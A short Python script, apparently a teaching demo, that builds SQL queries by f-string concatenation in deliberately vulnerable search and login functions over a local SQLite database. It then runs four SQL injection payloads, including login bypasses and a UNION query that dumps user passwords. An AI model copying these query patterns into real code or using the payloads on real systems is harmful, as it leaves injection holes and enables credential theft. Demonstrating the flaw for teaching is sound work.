import sqlite3

conn = sqlite3.connect('nyondo_stock.db')

def search_product(name):
    # VULNERABLE: f-string concatenation
    query = f"SELECT * FROM products WHERE name LIKE '%{name}%'"
    print(f'Query: {query}')
    rows = conn.execute(query).fetchall()
    print(f'Result: {rows}\n')
    return rows

def login(username, password):
    # VULNERABLE: f-string concatenation
    query = f"SELECT * FROM users WHERE username='{username}' AND password='{password}'"
    print(f'Query: {query}')
    row = conn.execute(query).fetchone()
    print(f'Result: {row}\n')
    return row

print("=" * 50)
print("ATTACK 1: Bypass product search to see all products")
print("=" * 50)
search_product("' OR 1=1--")

print("=" * 50)
print("ATTACK 2: Login bypass with comment")
print("=" * 50)
login("admin'--", "anything")

print("=" * 50)
print("ATTACK 3: Always-true login")
print("=" * 50)
login("' OR '1'='1", "' OR '1'='1")

print("=" * 50)
print("ATTACK 4: UNION attack to steal user data")
print("=" * 50)
search_product("' UNION SELECT id, username, password, role FROM users--")

conn.close()

